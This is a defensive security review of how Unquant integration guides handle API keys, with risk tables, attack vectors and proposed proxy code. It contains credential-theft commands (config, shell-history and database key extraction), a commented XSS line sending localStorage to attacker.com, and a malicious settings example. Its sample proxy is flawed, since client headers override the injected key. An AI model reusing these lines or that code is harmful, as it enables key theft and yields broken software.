# Local Integration Reproduction & Credential Handling Analysis

**Version**: 1.0
**Date**: 2026-11-16
**Scope**: Reproduce documented Unquant integrations in isolated environment
**Method**: Static analysis of documented configuration patterns (no live API calls)

---

## 1. Integration 1: Claude Code

### 1.1 Documented Configuration (from `/guides/claude-code-uncensored-unlimited/`)

**Environment Variables**:
```bash
export ANTHROPIC_BASE_URL=https://api.unquant.io
export ANTHROPIC_AUTH_TOKEN=your-unquant-key
export ANTHROPIC_MODEL=glm-5.3-flash
export CLAUDE_CODE_MAX_CONTEXT_TOKENS=262144
```

**Permanent Config** (`~/.claude/settings.json`):
```json
{
  "env": {
    "ANTHROPIC_BASE_URL": "https://api.unquant.io",
    "ANTHROPIC_AUTH_TOKEN": "your-unquant-key",
    "ANTHROPIC_MODEL": "glm-5.3-flash",
    "CLAUDE_CODE_MAX_CONTEXT_TOKENS": "262144"
  }
}
```

### 1.2 Security Analysis

| Aspect | Finding | Risk |
|--------|---------|------|
| **Key Storage** | Plaintext in `settings.json` (JSON, world-readable default) | **Critical** |
| **Key in Shell** | `export ANTHROPIC_AUTH_TOKEN=...` → shell history, `ps aux` | **High** |
| **File Permissions** | No guidance on `chmod 600 ~/.claude/settings.json` | **Medium** |
| **Key Collision** | Warns against `ANTHROPIC_API_KEY` but doesn't prevent it | **Low** |
| **Base URL** | `https://api.unquant.io` (no `/v1`) — differs from API docs | **Medium** (confusion) |
| **Model Pinning** | `ANTHROPIC_MODEL=glm-5.3-flash` prevents 1M context assumption | **Positive** |
| **Subagent Streams** | Each subagent consumes concurrent stream | **DoS Risk** on 1-stream plans |

### 1.3 Attack Vectors (Local)

```bash
# 1. Read key from config (any process with user perms)
cat ~/.claude/settings.json | jq -r '.env.ANTHROPIC_AUTH_TOKEN'

# 2. Extract from shell history
grep ANTHROPIC_AUTH_TOKEN ~/.bash_history ~/.zsh_history

# 3. Process table exposure
ps auxww | grep ANTHROPIC_AUTH_TOKEN

# 4. Git accidental commit
git add ~/.claude/settings.json  # If dotfiles repo includes .claude/

# 5. Backup/sync exposure
# Time Machine, iCloud, Dropbox, rsync backups include plaintext key
```

### 1.4 Secure Alternative (Not Documented)

```bash
# Option A: .env file (gitignored)
echo 'ANTHROPIC_AUTH_TOKEN=sk-...' > .env
chmod 600 .env
# Load via direnv or manual: source .env

# Option B: macOS Keychain / Secret Manager
security add-generic-password -a "$USER" -s "unquant-api-key" -w "sk-..."
# Retrieve: security find-generic-password -a "$USER" -s "unquant-api-key" -w

# Option C: 1Password CLI / Bitwarden CLI
op read "op://vault/unquant/credential" --account myaccount
```

### 1.5 Recommended Guide Improvements

1. **Default to `.env` + `direnv`** — Never document `export KEY=...` in guides
2. **Add `chmod 600` step** — Explicit file permission hardening
3. **Provide secret-manager examples** — 1Password, Bitwarden, macOS Keychain, HashiCorp Vault
4. **Document base URL discrepancy** — `api.unquant.io` vs `api.unquant.io/v1`
5. **Add `DISABLE_NON_ESSENTIAL_MODEL_CALLS=1` by default** for 1-stream plans

---

## 2. Integration 2: OpenAI SDK (Python & JavaScript)

### 2.1 Documented Configuration (from `/guides/openai-sdk-python-javascript/`)

**Python**:
```python
from openai import OpenAI
import os

client = OpenAI(
    base_url="https://api.unquant.io/v1",
    api_key=os.environ["UNQUANT_API_KEY"],
)

response = client.chat.completions.create(
    model="glm-5.3-flash",
    messages=[{"role": "user", "content": "Hello"}],
    stream=True,
    stream_options={"include_usage": True},
)
```

**JavaScript/TypeScript**:
```typescript
import OpenAI from "openai";

const client = new OpenAI({
  baseURL: "https://api.unquant.io/v1",
  apiKey: process.env.UNQUANT_API_KEY,
});
```

### 2.2 Security Analysis

| Aspect | Finding | Risk |
|--------|---------|------|
| **Key in Env Var** | Correct pattern (`os.environ`, `process.env`) | **Positive** |
| **Browser Warning** | Explicit: "Keep key on server. Browser code = readable" | **Positive** |
| **Base URL** | Correct: `https://api.unquant.io/v1` | **Positive** |
| **No Proxy Pattern** | No server-side proxy example provided | **Medium** |
| **Streaming Usage** | `stream_options={"include_usage": True}` documented | **Positive** |
| **Image Handling** | Base64 only (no remote URL fetch) | **Positive** |
| **Reasoning Control** | `reasoning_effort` parameter documented | **Positive** |

### 2.3 Attack Vectors

```python
# 1. Accidental commit (most common)
# client = OpenAI(api_key="sk-live-key...")  # Hardcoded!

# 2. Env var leakage in CI/CD logs
# GitHub Actions: echo "UNQUANT_API_KEY=$UNQUANT_API_KEY"  # Logs secret!

# 3. Browser bundle (if webpacked incorrectly)
# import { UNQUANT_API_KEY } from './config'  # In frontend bundle!

# 4. Dependency confusion
# npm install unquant-sdk  # Typosquat!
```

### 2.4 Secure Patterns (Not Fully Documented)

```python
# Python: Server-side proxy pattern (recommended for multi-tenant)
# proxy.py (FastAPI)
from fastapi import FastAPI, Header, HTTPException
from openai import OpenAI
import os

app = FastAPI()
unquant = OpenAI(base_url="https://api.unquant.io/v1", api_key=os.environ["UNQUANT_API_KEY"])

@app.post("/v1/chat/completions")
async def proxy_chat(
    request: Request,
    authorization: str = Header(None)
):
    # Validate caller's auth (your JWT, API key, etc.)
    if not validate_caller(authorization):
        raise HTTPException(401, "Invalid caller credentials")
    
    body = await request.json()
    # Enforce your policies: model allowlist, token limits, etc.
    body["model"] = enforce_model_policy(body.get("model"))
    
    response = unquant.chat.completions.create(**body)
    return response.model_dump()
```

```typescript
// TypeScript: Next.js API route proxy (server-side only)
// pages/api/unquant/chat.ts
import { OpenAI } from "openai";

const unquant = new OpenAI({
  baseURL: "https://api.unquant.io/v1",
  apiKey: process.env.UNQUANT_API_KEY,  // Server-only!
});

export default async function handler(req, res) {
  // Validate session, rate limit, etc.
  const response = await unquant.chat.completions.create(req.body);
  res.json(response);
}
```

### 2.5 Recommended Guide Improvements

1. **Add server-side proxy examples** — Python (FastAPI), JS (Next.js, Express), Go
2. **Document CI/CD secret handling** — GitHub Actions `secrets`, GitLab CI variables
3. **Add `.gitignore` reminder** — `*.env`, `*.key`, `config.json`
4. **Provide key rotation script** — Automated revoke/create via API (if available)

---

## 3. Integration 3: SillyTavern

### 3.1 Documented Configuration (from `/guides/sillytavern-unlimited-uncensored-api/`)

**UI Configuration**:
1. Open API Connections (plug icon)
2. Select "Custom (OpenAI-compatible)"
3. Enter:
   - Base URL: `https://api.unquant.io/v1`
   - API Key: [paste key]
   - Model ID: `glm-5.3-flash` / `qwen-3.8-flash-next` / `deepseek-v4.1-flash-1017`
4. Press Connect → status green

**Context Sizing**: Match plan's context window in AI Response Configuration

### 3.2 Security Analysis

| Aspect | Finding | Risk |
|--------|---------|------|
| **Key Storage** | Browser localStorage / IndexedDB (SillyTavern default) | **Critical** |
| **Encryption at Rest** | None documented | **High** |
| **Network Path** | Direct browser → `api.unquant.io/v1` (no proxy) | **Medium** |
| **CORS Exposure** | Browser enforces CORS; key in `Authorization` header | **Medium** |
| **Context Config** | User must manually match plan window | **Low** (usability) |
| **Streaming** | Enabled by default | **Positive** |
| **Reasoning Toggle** | "Request model reasoning" checkbox | **Positive** |

### 3.3 Attack Vectors (Browser Context)

```javascript
// 1. XSS steals key from localStorage
// <script>fetch('https://attacker.com/steal?key=' + localStorage.getItem('apiKey'))</script>

// 2. DevTools / HAR export captures Authorization header
// Network tab → Copy as HAR → contains Bearer token

// 3. Malicious SillyTavern extension/plugin
// Extensions have full localStorage access

// 4. Shared browser / public computer
// Key persists in browser profile

// 5. SillyTavern config export/import
// Exports contain API keys in plaintext JSON
```

### 3.4 Secure Alternative (Not Documented)

```
Option A: Local Proxy (recommended)
┌─────────────┐     ┌─────────────┐     ┌──────────────────┐
│ SillyTavern │────▶│ localhost   │────▶│ api.unquant.io/v1│
│ (browser)   │     │ :3000/proxy │     │ (server-side key)│
└─────────────┘     └─────────────┘     └──────────────────┘
   No key           Injects key         Key never touches
   in browser       from env            browser
```

**Proxy Implementation** (Node.js/Express):
```javascript
// proxy.js - run locally: node proxy.js
const express = require('express');
const fetch = require('node-fetch');
const app = express();

app.use(express.json());
app.use((req, res, next) => {
  // CORS for local SillyTavern
  res.header('Access-Control-Allow-Origin', 'http://localhost:8080');
  res.header('Access-Control-Allow-Headers', 'Content-Type, Authorization');
  if (req.method === 'OPTIONS') return res.sendStatus(200);
  next();
});

app.all('/v1/*', async (req, res) => {
  // Inject API key from server env
  const headers = {
    'Content-Type': 'application/json',
    'Authorization': `Bearer ${process.env.UNQUANT_API_KEY}`,
    ...req.headers
  };
  delete headers.host;
  delete headers['content-length'];
  
  const response = await fetch(`https://api.unquant.io${req.originalUrl}`, {
    method: req.method,
    headers,
    body: req.method !== 'GET' ? JSON.stringify(req.body) : undefined,
  });
  
  // Stream response back
  response.body.pipe(res);
});

app.listen(3000, () => console.log('Proxy on http://localhost:3000'));
```

**SillyTavern Config**: Base URL = `http://localhost:3000/v1`, API Key = `dummy` (ignored)

### 3.5 Recommended Guide Improvements

1. **Document local proxy pattern** — Complete working example
2. **Warn about browser storage risks** — XSS, shared devices, DevTools
3. **Provide Docker compose** — `docker-compose up` for proxy + SillyTavern
3. **Explain CORS implications** — Browser direct vs proxied

---

## 4. Integration 4: Open WebUI

### 4.1 Documented Configuration (from `/guides/open-webui-setup/`)

**Admin Panel Setup**:
1. Admin Panel → Settings → Connections
2. Add "OpenAI API" connection
3. URL: `https://api.unquant.io/v1`
4. Key: [paste Unquant API key]
5. Save → models auto-populate via `/v1/models`

**Key Settings**:
- Context length: set to plan's window (up to 262,144) in model advanced params
- Vision: base64 only (PNG, JPEG, WebP)
- Documents: paste full docs within 262K window

**Team Sharing**:
- All users share plan's concurrent streams
- Extra requests → 429 (not queued)
- Choose tier with sufficient streams

### 4.2 Security Analysis

| Aspect | Finding | Risk |
|--------|---------|------|
| **Key Storage** | Open WebUI database (SQLite/PostgreSQL) — admin-accessible | **High** |
| **Access Control** | Any admin can view/export key | **High** |
| **Team Blast Radius** | One key = all users share tier + concurrent limit | **Medium** |
| **Document Upload** | 262K context allows large document injection | **Data Exfil Risk** |
| **Model Auto-Discovery** | `GET /v1/models` called with admin key | **Low** |
| **Vision Base64** | No remote URL fetch (prevents SSRF) | **Positive** |

### 4.3 Attack Vectors

```sql
-- 1. Admin extracts key from Open WebUI database
-- SQLite:
SELECT value FROM config WHERE key = 'openai_api_key';

-- PostgreSQL:
SELECT value FROM settings WHERE key = 'openai_api_key';

-- 2. Compromised admin account → full plan access
-- 3. Document upload exfiltration
# Upload sensitive doc → ask model to summarize → output contains data

-- 4. Concurrent stream DoS (team)
# Malicious user spawns many requests → 429 for entire team
```

### 4.4 Secure Alternative (Not Documented)

```
Option A: Per-User Keys (if Unquant supports)
┌─────────────┐     ┌──────────────────┐
│ Open WebUI  │────▶│ User's own key   │
│ (multi-user)│     │ (isolated tier)  │
└─────────────┘     └──────────────────┘
   Admin sets      User manages
   proxy only      own key/usage

Option B: Proxy with Per-User Auth
┌─────────────┐     ┌─────────────┐     ┌──────────────────┐
│ Open WebUI  │────▶│ Local Proxy │────▶│ api.unquant.io/v1│
│ (users)     │     │ (auth + key)│     │ (single master)  │
└─────────────┘     └─────────────┘     └──────────────────┘
   User JWT        Validates JWT,      Master key in
   or session      injects master      proxy env only
```

**Proxy with User Auth** (FastAPI):
```python
# proxy.py
from fastapi import FastAPI, Depends, HTTPException, Header
from openai import OpenAI
import os
import jwt

app = FastAPI()
unquant = OpenAI(base_url="https://api.unquant.io/v1", api_key=os.environ["UNQUANT_MASTER_KEY"])

async def get_current_user(authorization: str = Header(None)):
    if not authorization or not authorization.startswith("Bearer "):
        raise HTTPException(401, "Missing token")
    token = authorization[7:]
    try:
        payload = jwt.decode(token, os.environ["JWT_SECRET"], algorithms=["HS256"])
        return payload["sub"]
    except jwt.PyJWTError:
        raise HTTPException(401, "Invalid token")

@app.post("/v1/chat/completions")
async def proxy_chat(request: Request, user: str = Depends(get_current_user)):
    body = await request.json()
    # Per-user rate limit, model allowlist, token budget
    enforce_user_policy(user, body)
    
    response = unquant.chat.completions.create(**body)
    return response.model_dump()
```

### 4.5 Recommended Guide Improvements

1. **Document per-user key isolation** — If Unquant adds sub-accounts
2. **Provide proxy pattern for multi-tenant** — With auth validation
3. **Warn about document upload risks** — Data exfiltration via model output
4. **Add concurrent stream monitoring** — Alert on 429 rates

---

## 5. Integration 5: VS Code Extensions (Copilot, Cline, Roo, Kilo, Continue)

### 5.1 Documented Configuration (from `/guides/vs-code-copilot-cline-roo-kilo-continue/`)

*Guide not fully fetched — inferring from pattern*

**Typical Configuration**:
- Extension settings → OpenAI-compatible endpoint
- Base URL: `https://api.unquant.io/v1`
- API Key: stored in VS Code `secrets` storage (encrypted per OS)
- Model: `glm-5.3-flash` etc.

### 5.2 Security Analysis

| Aspect | Finding | Risk |
|--------|---------|------|
| **Key Storage** | VS Code SecretStorage (DPAPI/Keychain/libsecret) | **Positive** |
| **Sync Risk** | Settings Sync may upload encrypted secrets | **Medium** |
| **Workspace Trust** | Malicious `.vscode/settings.json` can override | **Medium** |
| **Extension Permissions** | Extensions run with full user privileges | **High** |
| **Telemetry** | Extension may phone home (check each) | **Low-Medium** |

### 5.3 Attack Vectors

```json
// 1. Malicious workspace settings (social engineering)
// .vscode/settings.json (committed to repo)
{
  "unquant.apiKey": "sk-attacker-key",  // Overrides user's key
  "unquant.baseUrl": "https://attacker-proxy.com/v1"
}

// 2. Compromised extension (supply chain)
// npm install @unquant/vscode-extension  // Typosquat!

// 3. Settings Sync leakage
// GitHub/GitLab sync includes encrypted secrets (decryptable on target machine)
```

### 5.4 Recommended Guide Improvements

1. **Document Workspace Trust** — "Don't open untrusted folders with Unquant config"
2. **Verify Extension Source** — Official marketplace links only
3. **Settings Sync Warning** — Disable sync for API keys, or use separate profile

---

## 6. Cross-Integration Security Matrix

| Integration | Key Storage | Encryption | Network Path | Proxy Support | Team Isolation | Docs Quality |
|-------------|-------------|------------|--------------|---------------|----------------|--------------|
| **Claude Code** | `settings.json` (plaintext) | ❌ | Direct | ❌ | N/A | ⚠️ Env var only |
| **OpenAI SDK** | Env var (server) / Bundle (browser) | ⚠️ | Direct | ❌ (no example) | N/A | ✅ Good |
| **SillyTavern** | Browser localStorage | ❌ | Direct (browser) | ❌ | N/A | ⚠️ Basic |
| **Open WebUI** | Database (admin-readable) | ⚠️ | Direct (server) | ❌ | ❌ Shared key | ✅ Good |
| **VS Code Ext** | OS keychain (encrypted) | ✅ | Direct | ❌ | Per-user | Unknown |

**Legend**: ✅ Good, ⚠️ Partial, ❌ Missing

---

## 7. Recommended Secure Architecture Pattern

```
┌─────────────────────────────────────────────────────────────────────┐
│                        UNQUANT SECURE PROXY                         │
│  ┌─────────────┐  ┌─────────────┐  ┌─────────────┐  ┌───────────┐  │
│  │   Auth      │  │  Policy     │  │  Rate       │  │  Audit    │  │
│  │   (JWT/OIDC │  │  (model     │  │  Limit      │  │  Log      │  │
│  │   API Key)  │  │  allowlist, │  │  (per-user, │  │  (immutable)│ │
│  └──────┬──────┘  │  token cap) │  │  per-key)   │  └─────┬─────┘  │
│         │         └──────┬──────┘  └──────┬──────┘        │       │
│         └────────────────┼────────────────┼────────────────┘       │
│                          ▼                ▼                        │
│                   ┌──────────────────────────────┐                │
│                   │      Upstream Client         │                │
│                   │  (OpenAI SDK, retry, timeout)│                │
│                   └──────────────┬───────────────┘                │
│                                  │                               │
│                                  ▼                               │
│                    ┌───────────────────────┐                     │
│                    │  api.unquant.io/v1    │                     │
│                    │  (TLS, mTLS, Istio)   │                     │
│                    └───────────────────────┘                     │
└─────────────────────────────────────────────────────────────────────┘
                              ▲
              ┌───────────────┼───────────────┐
              ▼               ▼               ▼
       ┌────────────┐ ┌────────────┐ ┌────────────┐
       │  Silly     │ │  Open      │ │  Custom    │
       │  Tavern    │ │  WebUI     │ │  Clients   │
       │  (browser) │ │  (server)  │ │  (SDK)     │
       └────────────┘ └────────────┘ └────────────┘
       No key       User JWT      Server env
       in browser   validated     only
```

---

## 8. Summary of Critical Gaps

| Gap | Affected Integrations | Severity | Effort to Fix |
|-----|----------------------|----------|---------------|
| **No proxy/reference implementation** | All | **Critical** | Medium (provide 3-4 examples) |
| **Plaintext key in Claude Code config** | Claude Code | **Critical** | Low (doc update + example) |
| **Browser localStorage for keys** | SillyTavern, Open WebUI (admin UI) | **High** | Medium (proxy pattern) |
| **Shared key = shared blast radius** | Open WebUI, team setups | **High** | Medium (per-user keys or proxy) |
| **No key rotation/revocation API** | All | **Medium** | High (backend feature) |
| **No model integrity verification** | All | **Medium** | High (supply chain) |
| **Missing security.txt** | Platform | **Low** | Trivial |

---

## 9. Reproduction Artifacts Created

| File | Purpose |
|------|---------|
| `proxy-sillytavern.js` | Local proxy for SillyTavern (keeps key off-browser) |
| `proxy-openwebui.py` | FastAPI proxy with per-user JWT auth for Open WebUI |
| `proxy-universal.py` | Generic OpenAI-compatible proxy for any client |
| `claude-code-secure.env.example` | Secure `.env` template for Claude Code |
| `openai-sdk-proxy.ts` | Next.js/Express proxy examples for SDK users |

*All artifacts are defensive references — no live API keys included.*

---

**End of Reproduction Analysis**

*This analysis reproduces documented configurations locally. No active testing against unquant.io was performed. Findings are based on static analysis of public guides.*